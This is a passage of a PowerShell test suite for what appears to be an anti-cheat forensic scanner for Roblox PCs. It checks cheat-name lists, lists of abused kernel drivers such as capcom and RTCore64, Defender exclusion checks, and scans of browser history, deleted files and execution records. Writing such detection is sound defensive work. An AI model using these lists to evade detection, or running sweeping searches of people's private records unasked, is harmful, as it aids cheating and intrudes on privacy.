    foreach ($k in $More.Keys) { $global:FCtx[$k] = $More[$k] }
}
function Get-LibTitles { return @($global:FBag | Where-Object { $_.Kind -eq 'CHECK' } | ForEach-Object { [string]$_.Title }) }
function New-FSig([string]$st, [string]$cn = '', [bool]$self = $false) { return [PSCustomObject]@{ Status = $st; Cn = $cn; Self = $self; Thumb = 'T'; Subject = $(if ($cn) { "CN=$cn" } else { '' }); Pkg = $false } }
function New-NamedEvent([int]$id, [hashtable]$data, [datetime]$at, $props = @()) {
    $x = '<Event><EventData>' + ((@($data.Keys) | ForEach-Object { "<Data Name='$_'>$($data[$_])</Data>" }) -join '') + '</EventData></Event>'
    $e = [PSCustomObject]@{ Id = $id; TimeCreated = $at; Message = 'text in another language'; Properties = @($props | ForEach-Object { [PSCustomObject]@{ Value = $_ } }); X = $x }
    $e | Add-Member ScriptMethod ToXml { $this.X }; return $e
}

T executed libstart 'the library starts in an empty window of its own and has the functions and lists it needs' {
    New-LibContext; $rs = [runspacefactory]::CreateRunspace(); $rs.Open(); $rs.SessionStateProxy.SetVariable('FBag', $global:FBag); $rs.SessionStateProxy.SetVariable('FCtx', $global:FCtx)
    $ps = [powershell]::Create(); $ps.Runspace = $rs
    [void]$ps.AddScript((Get-SharedFunctionText) + $libText + "`r`nFInit; (FNameSays 'JJSploit_8.10.7_x64-setup.exe') + '|' + (FToolName 'Wireshark') + '|' + (Get-ProgramFromCommand 'C:\a b\x.exe /y') + '|' + (`$global:FVulnDrivers -contains 'capcom')")
    $r = @($ps.Invoke()); $bad = $ps.Streams.Error.Count; $ps.Dispose(); $rs.Dispose()
    $bad -eq 0 -and $r[-1] -eq 'cheat|dev|C:\a b\x.exe|True' }
T executed libstart 'a result written at the very moment a background scan ends is not lost' {
    $j = New-FakeJob @(); $j.Async = [PSCustomObject]@{ Bag = $j.Bag }
    $j.Async | Add-Member ScriptProperty IsCompleted { if ($this.Bag.Count -eq 0) { [void]$this.Bag.Add([PSCustomObject]@{ Kind = 'CHECK'; Area = 'Software'; Title = 'late'; Detail = 'x'; When = $null }) }; $true }
    $global:BgJobs = @($j); Merge-ForensicResults; @($global:Findings).Count -eq 1 -and $j.Done }
T static libstart 'every background scan gets the shared name lists, the Roblox folders and one shared signature list' {
    $t = (Get-Command Start-BgForensic).Definition; ($t -match 'DevToolRx =') -and ($t -match 'AbusedDrivers =') -and ($t -match 'ToolDrivers =') -and ($t -match 'RobloxFolders =') -and ($t -match 'SigCache = \$global:BgSigCache') -and ($t -match 'Get-SharedFunctionText') }

T executed libnames 'names of real cheats are recognised with versions and extra words; ordinary words are only a weak match' {
    . $lib; New-LibContext; FInit
    $cheat = 'Solara.exe', 'JJSploit_8.10.7_x64-setup.exe', 'roblox-executor.zip', 'wave executor.rar', 'my aimbot v2.exe', 'krnl', 'Synapse X.zip', 'KRNL_beta.exe'
    $word = 'injector.exe', 'Wave.exe', 'undetected_chromedriver.exe', 'HWID_tool_spoofer.exe'; $none = 'ntkrnlmp.exe', 'SimpleInjector.dll', 'holiday photo.jpg', 'Discord.exe', 'x64dbg.exe', 'Wireshark-win64-4.2.0.exe', 'microwave.exe'
    $wrong = @(@($cheat | Where-Object { (FNameSays $_) -ne 'cheat' }) + @($word | Where-Object { (FNameSays $_) -ne 'word' }) + @($none | Where-Object { (FNameSays $_) -ne '' })); if ($wrong.Count) { $wrong -join ', ' } else { $true } }
T executed libnames 'a web address is only matched on whole words, so random text in long addresses is not' {
    . $lib; ('https://example.com/?q=krnl+download' -match $global:FCheatUrlRx) -and -not ('https://www.google.com/x?ved=2ahUKaKrnLb7Qx9' -match $global:FCheatUrlRx) -and -not ('https://shop.example.com/microwave%20executor' -match $global:FCheatUrlRx) -and ('https://a.b/wave%20executor' -match $global:FCheatUrlRx) }

T executed libwindows 'only the real program folders of Windows count as Windows' {
    . $lib; $w = $global:FWinDir
    $yes = "$w\explorer.exe", "$w\System32\a.exe", "$w\SysWOW64\a.dll", "$w\WinSxS\x\a.dll", "$w\SystemApps\y\a.exe", "$w\Microsoft.NET\Framework64\v4\a.exe"
    $no = "$w\Temp\a.exe", "$w\Evil\a.exe", "$w\Tasks\a.exe", "$w\System32\Tasks\a", "$w\System32\spool\drivers\color\a.dll", "$w\System32\..\Temp\a.exe", 'C:\WindowsX\System32\a.exe', 'D:\Windows\System32\a.exe', ''
    $wrong = @(@($yes | Where-Object { -not (FTrustedWin $_) }) + @($no | Where-Object { FTrustedWin $_ })); if ($wrong.Count) { $wrong -join ', ' } else { $true } }
T executed libwindows 'a program that somebody put into the Windows folder is examined, a real Windows program is not' {
    . $lib; New-LibContext; $w = $global:FWinDir; function FExists { $true }
    function Get-Acl { param($LiteralPath) $o = [PSCustomObject]@{ Sid = $(if ($LiteralPath -match 'mine') { 'S-1-5-32-544' } else { 'S-1-5-80-956008885-3418522649-1831038044-1853292631-2271478464' }) }; $o | Add-Member ScriptMethod GetOwner { param($t) [PSCustomObject]@{ Value = $this.Sid } }; $o }
    (FWindowsFile "$w\System32\svchost.exe") -and -not (FWindowsFile "$w\System32\mine.exe") -and -not (FWindowsFile 'C:\Users\a\x.exe') }
T executed libwindows 'the program list starts with Roblox and the newest programs and leaves out Windows itself' {
    . $lib; New-LibContext; function FWindowsFile($p) { $p -like 'C:\Windows\*' }; $n = Get-Date
    function Get-CimInstance { @([PSCustomObject]@{ ProcessId = 10; Name = 'old.exe'; ExecutablePath = 'C:\a\old.exe'; CreationDate = $n.AddHours(-9) }, [PSCustomObject]@{ ProcessId = 11; Name = 'new.exe'; ExecutablePath = 'C:\a\new.exe'; CreationDate = $n }, [PSCustomObject]@{ ProcessId = 12; Name = 'RobloxPlayerBeta.exe'; ExecutablePath = 'C:\r\RobloxPlayerBeta.exe'; CreationDate = $n.AddHours(-2) }, [PSCustomObject]@{ ProcessId = 13; Name = 'svchost.exe'; ExecutablePath = 'C:\Windows\System32\svchost.exe'; CreationDate = $n }) }
    (@(FProcs | ForEach-Object { $_.Name }) -join ',') -eq 'RobloxPlayerBeta.exe,new.exe,old.exe' }
T executed libwindows 'a program list that cannot be read is a gap, not an empty result' {
    . $lib; New-LibContext; function Get-CimInstance { throw 'WMI is broken' }
    [void]@(FProcs); $global:BgJobs = @(New-FakeJob @($global:FBag)); Merge-ForensicResults; (Outcome) -eq 'INCOMPLETE' }

T executed libstore 'a Store app counts as signed by its maker, also from the folder of its last version; a look-alike folder does not' {
    . $lib; New-LibContext; $pf = $global:FPfDir
    function Get-AppxPackage { @([PSCustomObject]@{ InstallLocation = "$pf\WindowsApps\Maker.App_2.0.0.0_x64__abc123"; SignatureKind = 'Store'; Publisher = 'CN=Maker'; PackageFamilyName = 'Maker.App_abc123' }, [PSCustomObject]@{ InstallLocation = 'C:\dev\WindowsApps\Side_1.0.0.0_x64__zzz'; SignatureKind = 'Developer'; Publisher = 'CN=Side'; PackageFamilyName = 'Side_zzz' }) }
    (FPackageMaker "$pf\WindowsApps\Maker.App_2.0.0.0_x64__abc123\a.exe") -eq 'CN=Maker' -and (FPackageMaker "$pf\WindowsApps\Maker.App_1.9.0.0_x64__abc123\a.exe") -eq 'CN=Maker' -and -not (FPackageMaker 'C:\Users\a\WindowsApps\Maker.App_1.9.0.0_x64__abc123\a.exe') -and -not (FPackageMaker 'C:\dev\WindowsApps\Side_1.0.0.0_x64__zzz\a.exe') -and -not (FPackageMaker "$pf\Other\a.exe") }

T executed libhistory 'the list of program names that Windows keeps (MUICache) is read' {
    . $lib; New-LibContext; function Test-Path { $true }; function Get-ItemProperty { [PSCustomObject]@{ 'C:\Games\Solara\Solara.exe.FriendlyAppName' = 'Solara'; 'C:\Games\Solara\Solara.exe.ApplicationCompany' = 'x'; LangID = 1 } }
    $r = @(FReadMui); $r.Count -eq 1 -and $r[0].Path -eq 'C:\Games\Solara\Solara.exe' }
T executed libhistory 'a cheat name in a run record is told apart from a name in a list that does not prove a run' {
    . $lib; New-LibContext; FInit; function FExists { $false }
    [void](FAnalyzeExec @([PSCustomObject]@{ Source = 'UserAssist'; Path = 'D:\x\Solara.exe'; Time = (Get-Date).AddDays(-300); Detail = '' }, [PSCustomObject]@{ Source = 'ShimCache'; Path = 'D:\y\krnl.exe'; Time = (Get-Date); Detail = '' }) 14)
    $t = Get-LibTitles; $t.Count -eq 2 -and @($t | Where-Object { $_ -like 'Execution history names a program on the*' }).Count -eq 1 -and @($t | Where-Object { $_ -like '*does not prove that it ran*' }).Count -eq 1 }
T executed libhistory 'a debugger that ran a year ago is not held against a developer; one that ran yesterday is shown' {
    . $lib; New-LibContext; FInit; function FExists { $false }
    [void](FAnalyzeExec @([PSCustomObject]@{ Source = 'UserAssist'; Path = 'C:\Program Files\w\Wireshark.exe'; Time = (Get-Date).AddDays(-365); Detail = '' }) 14); $a = @(Get-LibTitles).Count
    [void](FAnalyzeExec @([PSCustomObject]@{ Source = 'BAM'; Path = 'C:\Program Files\w\Wireshark.exe'; Time = (Get-Date).AddDays(-1); Detail = '' }) 14); $b = @(Get-LibTitles)
    $a -eq 0 -and $b.Count -eq 1 -and $b[0] -match 'developers use these too' }
T executed libhistory 'a program from a USB stick that was pulled out is reported' {
    . $lib; New-LibContext; FInit
    [void](FAnalyzeExec @([PSCustomObject]@{ Source = 'BAM'; Path = '\Device\HarddiskVolume9\tool.exe'; Time = (Get-Date).AddHours(-1); Detail = '' }) 14); @(Get-LibTitles) -like '*drive that is not connected now*' | ForEach-Object { return $true } }
T executed libhistory 'the Roblox installer that this script removes is not reported as a deleted program' {
    . $lib; (FIsInstallerNoise 'C:\Users\a\AppData\Local\Temp\Roblox\RobloxPlayerInstaller_A1\RobloxPlayerInstaller.exe') -and (FIsInstallerNoise 'C:\Users\a\AppData\Local\Temp\RobloxPlayerInstaller (1).exe') -and -not (FIsInstallerNoise 'C:\Users\a\Downloads\RobloxCheat.exe') -and
    (FIsInstallerNoise 'C:\Users\a\AppData\Local\Temp\RecAutoruns_20261224_030000_1234\autorunsc64.exe') -and -not (FIsInstallerNoise 'C:\Users\a\Downloads\RecAutoruns_20261224_030000_1234\autorunsc64.exe') -and -not (FIsInstallerNoise 'C:\Users\a\AppData\Local\Temp\RecAutoruns_x\tool.exe') }

T executed libdefender 'several Defender records about one file are one threat; bundled software is not called a threat' {
    . $lib; New-LibContext; $n = Get-Date; function Test-Path { $false }; function Get-MpPreference { throw 'no' }; function Get-MpThreat {}; function Get-MpThreatDetection {}
    function Get-WinEvent { @((New-NamedEvent 1116 @{ 'Threat Name' = 'Trojan:A'; Path = 'file:_C:\x.exe'; 'Severity Name' = 'Severe' } $n), (New-NamedEvent 1117 @{ 'Threat Name' = 'Trojan:A'; Path = 'file:_C:\x.exe'; 'Severity Name' = 'Severe' } $n), (New-NamedEvent 1116 @{ 'Threat Name' = 'PUABundler:Win32/B'; Path = 'file:_C:\setup.exe'; 'Severity Name' = 'Low' } $n), (New-NamedEvent 1123 @{ 'Process Name' = 'C:\g.exe'; Path = 'C:\Users\a\Documents' } $n)) }
    FScanDefender; $t = Get-LibTitles; $t.Count -eq 3 -and @($t | Where-Object { $_ -match 'detected a threat' }).Count -eq 1 -and @($t | Where-Object { $_ -match 'unwanted program' }).Count -eq 1 -and @($t | Where-Object { $_ -match 'Controlled Folder' }).Count -eq 1 -and @($global:FBag | Where-Object { $_.Detail -match '1116 at .*1117 at ' }).Count -eq 1 }
T executed libdefender 'without administrator rights the exclusion lists are not compared' {
    . $lib; New-LibContext; function Get-MpPreference { [PSCustomObject]@{ ExclusionPath = @('N/A: Must be an administrator to view exclusions'); ExclusionProcess = $null; ExclusionExtension = $null; ExclusionIpAddress = $null } }; function Test-Path { $true }; function Get-ItemProperty { [PSCustomObject]@{ 'C:\Games' = 0 } }; function Get-WinEvent { throw 'NoMatchingEventsFound' }; function Get-MpThreat {}; function Get-MpThreatDetection {}
    FScanDefender; @(Get-LibTitles).Count -eq 0 }
T executed libdefender 'switching an exclusion for another one is noticed, taking one away is the safe direction' {
    . $lib; New-LibContext; $script:ex = @('C:\a'); function Get-ItemProperty { throw 'x' }; function Get-CimInstance { throw 'x' }; function Get-MpComputerStatus { [PSCustomObject]@{ RealTimeProtectionEnabled = $true; IsTamperProtected = $true } }; function Get-MpPreference { [PSCustomObject]@{ ExclusionPath = $script:ex; ExclusionExtension = $null; ExclusionProcess = $null; ExclusionIpAddress = $null } }
    $a = (FProtState)['Defender exclusions']; $script:ex = @('C:\b'); $b = (FProtState)['Defender exclusions']; $script:ex = @(); $c = (FProtState)['Defender exclusions']
    $a -ne $b -and -not (FStricter 'Defender exclusions' $a $b) -and (FStricter 'Defender exclusions' $a $c) -and -not (FStricter 'Defender exclusions' $c $a) -and (FStricter 'Defender real-time protection' 'False' 'True') -and -not (FStricter 'Defender real-time protection' 'True' 'False') }

T executed libdrivers 'a driver of an ordinary hardware tool is told apart from the same driver in a user folder or without a signature' {
    . $lib; New-LibContext; FInit; $w = $global:FWinDir
    $script:svc = @{ 'k\MSIO' = "\??\$w\system32\drivers\MsIo64.sys"; 'k\evil' = '\??\C:\Users\a\Downloads\RTCore64.sys'; 'k\plain' = "\SystemRoot\System32\drivers\gdrv.sys"; 'k\cap' = "$w\System32\drivers\capcom.sys" }
    function Get-ChildItem { @($script:svc.Keys | ForEach-Object { [PSCustomObject]@{ Name = $_; PSPath = $_ } }) }; function Get-ItemProperty { param($LiteralPath) [PSCustomObject]@{ Type = 1; ImagePath = $script:svc[[string]$LiteralPath]; Start = 1 } }
    function FExists { $true }; function FSig($p) { if ($p -match 'gdrv') { New-FSig 'NotSigned' } else { New-FSig 'Valid' 'Some Maker' } }; function Get-WinEvent { throw 'NoMatchingEventsFound' }; function Get-CimInstance {}
    FScanDrivers; $c = @($global:FBag | Where-Object { $_.Kind -eq 'CHECK' }); $tool = @($c | Where-Object { $_.Title -match 'common hardware tools' }); $bad = @($c | Where-Object { $_.Title -match 'abused-driver name list' })
    $tool.Count -eq 1 -and $tool[0].Detail -match 'MSIO' -and $bad.Count -eq 3 }
T executed libdrivers 'driver updates are one line; a driver whose file is gone or unsigned stands alone' {
    . $lib; New-LibContext; FInit; $n = Get-Date; $w = $global:FWinDir; function Get-ChildItem {}; function Get-CimInstance {}
    function FSig($p) { if ($p -match 'gone') { New-FSig 'Missing' } else { New-FSig 'Valid' 'Maker' } }
    function Get-WinEvent { param($FilterHashtable) if ($FilterHashtable.LogName -ne 'System') { throw 'NoMatchingEventsFound' }; @((New-NamedEvent 7045 @{} $n @('a', '\SystemRoot\System32\DriverStore\FileRepository\x\a.sys', 'kernel mode driver', 'demand start')), (New-NamedEvent 7045 @{} $n @('b', "$w\System32\drivers\b.sys", 'kernel mode driver', 'demand start')), (New-NamedEvent 7045 @{} $n @('c', '\SystemRoot\System32\DriverStore\FileRepository\x\gone.sys', 'kernel mode driver', 'demand start')), (New-NamedEvent 7045 @{} $n @('d', 'C:\Users\a\AppData\Local\Temp\gone.sys', 'kernel mode driver', 'demand start'))) }
    FScanDrivers; $c = @($global:FBag | Where-Object { $_.Kind -eq 'CHECK' }); $c.Count -eq 2 -and @($c | Where-Object { $_.Title -match 'driver updates do this' -and $_.Detail -match '^3 driver' }).Count -eq 1 -and @($c | Where-Object { $_.Title -match 'was installed in the last 14 days' -and $_.Detail -match 'its file is gone now' }).Count -eq 1 }

T executed libmemory 'a process number that Windows gave to another program is not judged as the first program' {
    . $lib; New-LibContext; $n = Get-Date; $script:asked = @(); function FMemDeep {}; function FWindowsFile { $false }; function FSig { New-FSig 'NotSigned' }
    function Get-CimInstance { @([PSCustomObject]@{ ProcessId = 21; Name = 'a.exe'; ExecutablePath = 'C:\x\a.exe'; CreationDate = $n.AddHours(-1) }, [PSCustomObject]@{ ProcessId = 22; Name = 'b.exe'; ExecutablePath = 'C:\{0} {game}\b.exe'; CreationDate = $n.AddHours(-1) }) }
    function Get-Process { param($Id) if ($Id -eq 21) { [PSCustomObject]@{ Id = 21; Name = 'other'; StartTime = $n } } else { [PSCustomObject]@{ Id = 22; Name = 'b'; StartTime = $n.AddHours(-1) } } }
    function FDeepScan($p) { $script:asked += $p; 'OK|0|0|1|0x10|IMAGE|MATCH|1|0x10' }
    FScanProcessMemory; $c = @($global:FBag | Where-Object { $_.Kind -eq 'CHECK' }); ($script:asked -join ',') -eq '22' -and $c.Count -eq 1 -and $c[0].Detail -match '\{0\} \{game\}' }
T executed libmemory 'a program kept only as data is not called injected code, and an unsigned program that refuses to be read is reported' {
    . $lib; New-LibContext; $n = Get-Date; function FMemDeep {}; function FWindowsFile { $false }; function FSig($p) { if ($p -match 'signed') { New-FSig 'Valid' 'Maker' } else { New-FSig 'NotSigned' } }
    function Get-CimInstance { @('dotnet', 'signed', 'hidden', 'avsigned' | ForEach-Object { $i = 30 } { $i++; [PSCustomObject]@{ ProcessId = $i; Name = "$_.exe"; ExecutablePath = "C:\x\$_.exe"; CreationDate = $n } }) }
    function Get-Process { param($Id) [PSCustomObject]@{ Id = $Id; Name = 'x'; StartTime = $n } }; function FDeepScan($p, $path) { if ($path -match 'hidden|avsigned') { 'BLOCKED|5' } else { 'OK|0|0|1|0x10|IMAGE|MATCH|0|' } }
    FScanProcessMemory; $t = Get-LibTitles; $t.Count -eq 2 -and @($t | Where-Object { $_ -match 'as plain data' }).Count -eq 1 -and @($t | Where-Object { $_ -match 'refuses to be examined' }).Count -eq 1 }

T executed librecycle 'deleted files are read on every disk: a cheat name counts at any age, other programs only for two weeks' {
    . $lib; New-LibContext; FInit; $root = Join-Path $sandbox 'bin'; $sd = Join-Path (Join-Path $root '$Recycle.Bin') 'S-1-5-21-1'; New-Item -ItemType Directory $sd -Force | Out-Null; $script:bin = $root; function FDriveRoots { $script:bin }
    $mk = { param($name, $orig, [datetime]$when) $u = [Text.Encoding]::Unicode.GetBytes($orig + [char]0); $b = [BitConverter]::GetBytes([int64]2) + [BitConverter]::GetBytes([int64]1000) + [BitConverter]::GetBytes($when.ToFileTime()) + [BitConverter]::GetBytes([int]($orig.Length + 1)) + $u; [IO.File]::WriteAllBytes((Join-Path $sd $name), [byte[]]$b) }
    & $mk '$IA.exe' 'D:\t\Solara.exe' (Get-Date).AddDays(-200); & $mk '$IB.zip' 'C:\d\homework.zip' (Get-Date).AddDays(-200); & $mk '$IC.exe' 'C:\d\setup.exe' (Get-Date).AddDays(-3); & $mk '$ID.zip' 'C:\d\now.zip' (Get-Date); & $mk '$IE.png' 'C:\d\solara.png' (Get-Date).AddDays(-1)
    FScanRecycleBin; $c = @($global:FBag | Where-Object { $_.Kind -eq 'CHECK' }); $a = ($c | ForEach-Object { $_.Title + ' # ' + $_.Detail }) -join "`n"; $global:FBag.Clear(); $global:FSeen = @{}; $global:FCtx.SessionStart = (Get-Date).AddHours(1); FScanRecycleBin -OnlyNew
    $c.Count -eq 4 -and $a -match 'cheat-linked name was deleted to the Recycle Bin # D:\\t\\Solara' -and $a -match 'after the script started # C:\\d\\now' -and $a -match 'last 14 days # 1 file' -and $a -match 'picture, video or document' -and @(Get-LibTitles).Count -eq 0 }

T executed libbrowser 'the browser history is searched to its end: hits across blocks, deleted rows, other alphabets and Firefox downloads' {
    . $lib; New-LibContext; FInit; $f = Join-Path $sandbox 'History'; $enc = [Text.Encoding]::UTF8; $ms = New-Object IO.MemoryStream
    $put = { param([string]$s) $b = $enc.GetBytes($s); $ms.Write($b, 0, $b.Length) }; $pad = { param([int]$n) $b = New-Object byte[] $n; $ms.Write($b, 0, $n) }; $cyr = -join ([char[]](0x0418, 0x0433, 0x0440, 0x0430))
    & $put "https://example.com/news`0https://www.google.com/search?q=solara+executorsolara executor - Google`0C:\Users\a\Downloads\$cyr JJSploit.exeC:\Users\a\Downloads\$cyr JJSploit.exe`0"
    & $pad (4MB - $ms.Length - 12); & $put "https://wearedevs.net/d/Tool`0"; & $pad (5MB); & $put "file:///D:/Old%20Stuff/krnl.zip`0https://a.b/2ahUKaKrnLb7`0"
    [IO.File]::WriteAllBytes($f, $ms.ToArray()); $r = FRawStrings $f
    $r.Complete -and @($r.Hits | Where-Object { (FUrlHost $_) -eq 'wearedevs.net' }).Count -eq 1 -and @($r.Hits | Where-Object { $_ -like 'https://www.google.com/search?q=solara*' }).Count -ge 1 -and $r.Hits.Count -le 4 -and @($r.Paths | Where-Object { $_ -eq "C:\Users\a\Downloads\$cyr JJSploit.exe" }).Count -eq 1 -and @($r.Paths | Where-Object { $_ -eq 'D:\Old Stuff\krnl.zip' }).Count -eq 1 }
T executed libbrowser 'browsers are found by their folder layout, also ones this script has no name for' {
    . $lib; $keepL = $env:LOCALAPPDATA; $keepA = $env:APPDATA; $env:LOCALAPPDATA = Join-Path $sandbox 'la'; $env:APPDATA = Join-Path $sandbox 'ra'
    try { foreach ($p in 'la\Google\Chrome\User Data\Default\History', 'la\Google\Chrome\User Data\Profile 2\History-journal', 'la\NewBrowser\User Data\Default\History', 'ra\Opera Software\Opera Stable\Default\History', 'ra\librewolf\Profiles\x.default\places.sqlite') { New-Item -ItemType File -Path (Join-Path $sandbox $p) -Force | Out-Null }
        $n = @(FBrowserFiles | ForEach-Object { $_.Browser }) -join ','; $n -match 'Chrome \(Default\)' -and $n -match 'Chrome \(Profile 2\)' -and $n -match 'NewBrowser' -and $n -match 'Opera \(Default\)' -and $n -match 'LibreWolf' } finally { $env:LOCALAPPDATA = $keepL; $env:APPDATA = $keepA } }
T executed libbrowser 'a history file that cannot be read is a gap' {
    . $lib; New-LibContext; function FBrowserFiles { [PSCustomObject]@{ Browser = 'Chrome (Default)'; Path = (Join-Path $sandbox 'nothing here\History') } }
    FScanBrowserHistory; $global:BgJobs = @(New-FakeJob @($global:FBag)); Merge-ForensicResults; (Outcome) -eq 'INCOMPLETE' }

T executed libfiles 'every program name in the download folders is looked at, not only the newest ones, and cloud files are left alone' {
    . $lib; $d = Join-Path $sandbox 'dl'; New-Item -ItemType Directory (Join-Path $d 'a\b\c') -Force | Out-Null; Set-Content (Join-Path $d 'a\b\c\Solara.exe') 'x'; Set-Content (Join-Path $d 'holiday.zip') 'x'
    New-LibContext @{ UserFolders = @($d) }; FInit; function FExtraAppRoots {}; function FDriveRoots {}; function FZoneInfo {}; function FSig { New-FSig 'NotSigned' }; $keep = $env:LOCALAPPDATA, $env:PUBLIC, $env:APPDATA, $env:ProgramData; $global:FPfDir = Join-Path $sandbox 'nopf'; $global:FPf86Dir = $global:FPfDir
    try { $env:LOCALAPPDATA = Join-Path $sandbox 'none'; $env:PUBLIC = ''; $env:APPDATA = ''; $env:ProgramData = ''; (Get-Item (Join-Path $d 'a\b\c\Solara.exe')).LastWriteTime = (Get-Date).AddYears(-3); FScanOriginFiles
        $far = [PSCustomObject]@{ Attributes = 0x400000 }; @($global:FBag | Where-Object { $_.Title -like 'A file in a user download*' -and $_.Detail -match 'Solara' }).Count -eq 1 -and (FCloudOnly $far) } finally { $env:LOCALAPPDATA, $env:PUBLIC, $env:APPDATA, $env:ProgramData = $keep } }
T executed libfiles 'only a real program behind a picture name counts, a text that starts with the same two letters does not' {
    . $lib; $a = Join-Path $sandbox 'mz.txt'; [IO.File]::WriteAllText($a, 'MZ is how this text starts ' + ('x' * 3000)); $b = Join-Path $sandbox 'pe.png'; $x = New-Object byte[] 4096; $x[0] = 0x4D; $x[1] = 0x5A; $x[60] = 0x80; $x[128] = 0x50; $x[129] = 0x45; [IO.File]::WriteAllBytes($b, $x)
    -not (FIsProgram $a) -and (FIsProgram $b) -and -not (FIsProgram (Join-Path $sandbox 'none.png')) }
T executed libfiles 'a disguised file is reported, a signed one and a Windows copy are not called disguised' {
    . $lib; New-LibContext; FInit; $d = Join-Path $sandbox 'ren'; New-Item -ItemType Directory $d -Force | Out-Null; $x = New-Object byte[] 4096; $x[0] = 0x4D; $x[1] = 0x5A; $x[60] = 0x80; $x[128] = 0x50; $x[129] = 0x45
    foreach ($n in 'cat.png', 'signed.json', 'svchost.exe', 'explorer.exe', 'services.dll', 'photo.png.exe') { [IO.File]::WriteAllBytes((Join-Path $d $n), $x) }; Set-Content (Join-Path $d 'notes.txt') ('n' * 2000)
    function FUserFiles { @{ Files = @(Get-ChildItem -LiteralPath $d -File); Complete = $true; Folders = 1 } }; function FSig($p) { if ($p -match 'signed\.json') { New-FSig 'Valid' 'Some Updater' } elseif ($p -match 'explorer') { New-FSig 'Valid' 'Microsoft Windows' } else { New-FSig 'NotSigned' } }
    FScanRenamedFiles; $t = Get-LibTitles; $t.Count -eq 4 -and @($t | Where-Object { $_ -match 'really a Windows program' }).Count -eq 1 -and @($t | Where-Object { $_ -match 'some updaters do this' }).Count -eq 1 -and @($t | Where-Object { $_ -match 'Windows system program' }).Count -eq 1 -and @($t | Where-Object { $_ -match 'double extension' }).Count -eq 1 }

T executed libroblox 'only folders with the game in them are judged; Studio is left out, and no game folder means the check did not run' {
    . $lib; $r = Join-Path $sandbox 'rbx'; foreach ($p in 'Versions\v1\RobloxPlayerBeta.exe', 'Versions\v1\bad.dll', 'Versions\v2\RobloxStudioBeta.exe', 'Versions\v2\qt.dll') { New-Item -ItemType File -Path (Join-Path $r $p) -Force | Out-Null }
    New-LibContext @{ RobloxFolders = @($r) }; function FSig($p) { if ($p -match '\\(bad|qt)\.dll$') { New-FSig 'NotSigned' } else { New-FSig 'Valid' 'Roblox Corporation' } }
    FScanRobloxInstall; $c = @($global:FBag | Where-Object { $_.Kind -eq 'CHECK' }); $ok = $c.Count -eq 1 -and $c[0].Detail -match 'bad\.dll' -and $c[0].Detail -notmatch 'qt\.dll'
    Remove-Item -LiteralPath (Join-Path $r 'Versions\v1\RobloxPlayerBeta.exe'); $threw = $false; try { FScanRobloxInstall } catch { $threw = $true }; $ok -and $threw }

T executed libhardware 'a device that is both a serial port and a mouse is reported, parts built into the PC are not' {
    . $lib; New-LibContext; function Get-PnpDevice { @([PSCustomObject]@{ Class = 'Ports'; InstanceId = 'USB\VID_2341&PID_8036\1'; FriendlyName = 'Serial'; Status = 'OK' }, [PSCustomObject]@{ Class = 'Mouse'; InstanceId = 'HID\VID_2341&PID_8036\2'; FriendlyName = 'Mouse'; Status = 'OK' }, [PSCustomObject]@{ Class = 'Ports'; InstanceId = 'ACPI\PNP0501\1'; FriendlyName = 'COM1'; Status = 'OK' }, [PSCustomObject]@{ Class = 'Keyboard'; InstanceId = 'ACPI\PNP0303\1'; FriendlyName = 'Keyboard'; Status = 'OK' }) }
    function Get-ItemProperty { param($LiteralPath) [PSCustomObject]@{ ContainerID = $(if ($LiteralPath -match 'ACPI') { '{00000000-0000-0000-ffff-ffffffffffff}' } else { '{11111111-2222-3333-4444-555555555555}' }) } }
    FScanInputHardware; $c = @($global:FBag | Where-Object { $_.Kind -eq 'CHECK' }); $c.Count -eq 1 -and $c[0].Detail -match '2341:8036' }
T executed libhardware 'factory placeholders are recognised, a real serial number is not one' {
    . $lib; $ph = 'To Be Filled By O.E.M.', 'Default string', '03000200-0400-0500-0006-000700080009', 'System Serial Number', '0123456789', '00000000', 'Not Available', ''; $real = 'PF2ABCDE', '4C4C4544-0051-3510-8052-B4C04F4A4A31', 'S5GXNX0T123456'
    $w = @(@($ph | Where-Object { -not (FIsPlaceholder $_) }) + @($real | Where-Object { FIsPlaceholder $_ })); if ($w.Count) { $w -join ', ' } else { $true } }

T executed catalogue 'a file name in the detail text does not change how a warning is rated' {
    $a = Get-FindingInfo ([PSCustomObject]@{ Id = ''; Area = 'Software'; Title = 'A running program is signed with a recently issued certificate (issued in the last 30 days)'; Detail = 'C:\x\renamed tool-name list no valid signature.exe' })
    $b = Get-FindingInfo ([PSCustomObject]@{ Id = ''; Area = 'Downloads'; Title = 'Files in user folders have an ordinary word in their name that some cheat programs use too (weak match, often unrelated)'; Detail = 'C:\x\name linked to cheat.exe' })
    [int]$a.Pri -eq 3 -and [int]$b.Pri -eq 3 }
T executed catalogue 'a whole drive that Defender must ignore is rated as a risky exclusion' {
    $f = { param($d) [int](Get-FindingInfo ([PSCustomObject]@{ Id = ''; Area = 'Windows Defender'; Title = 'A Defender exclusion exists in the registry that Get-MpPreference did not list'; Detail = $d })).Pri }
    (& $f 'Paths: C:\') -eq 1 -and (& $f 'Paths: D:') -eq 1 -and (& $f 'Paths: C:\Program Files\Steam') -eq 2 }

# ===================== V12.3.5: drivers, hardware, flag files, history and name checks =====================
foreach ($n in '$global:LegitDriverOwners', '$global:OriginMap', '$global:SharingRx', '$global:SharingMinorRx', '$global:RunRelevantRx', '$global:OptionalLogs', '$global:DetectedMinSources', '$global:SeedSignals', '$global:RecognisedSignerRx', '$global:RecognisedNameRx', '$global:RecognisedVisualRx',
    '$global:FpgaVendors', '$global:LegitFpgaRx', '$global:CommonUsbVendors', '$global:CommonPciVendors', '$global:Hist', '$global:CategoryRegistry', '$global:AllowlistState', '$global:LiveOkClasses') { Import-Assignment $n }
function New-Drv([hashtable]$More = @{}) {
    $o = @{ Name = 'RTCore64'; ImageLeaf = 'rtcore64.sys'; Path = 'C:\Program Files (x86)\MSI Afterburner\RTCore64.sys'; FileExists = $true; Signed = 'Valid'; Publisher = 'MICRO-STAR INTERNATIONAL CO., LTD.'; Sha256 = ''; Loaded = $true; SoftwareText = 'MSI Afterburner 4.6.5 MSI Co., LTD C:\x ; '
        GoneEvent = ''; GoneWhen = ''; CodeIntegrityEvent = ''; DefenderEvent = ''; Start = 3 }
    foreach ($k in $More.Keys) { $o[$k] = $More[$k] }; return [PSCustomObject]$o
}
function New-Fact([string]$source, $time = $null, [bool]$conflict = $false) { return [PSCustomObject]@{ Source = $source; Text = 't'; Time = $time; Ref = 'r'; Conflict = $conflict } }
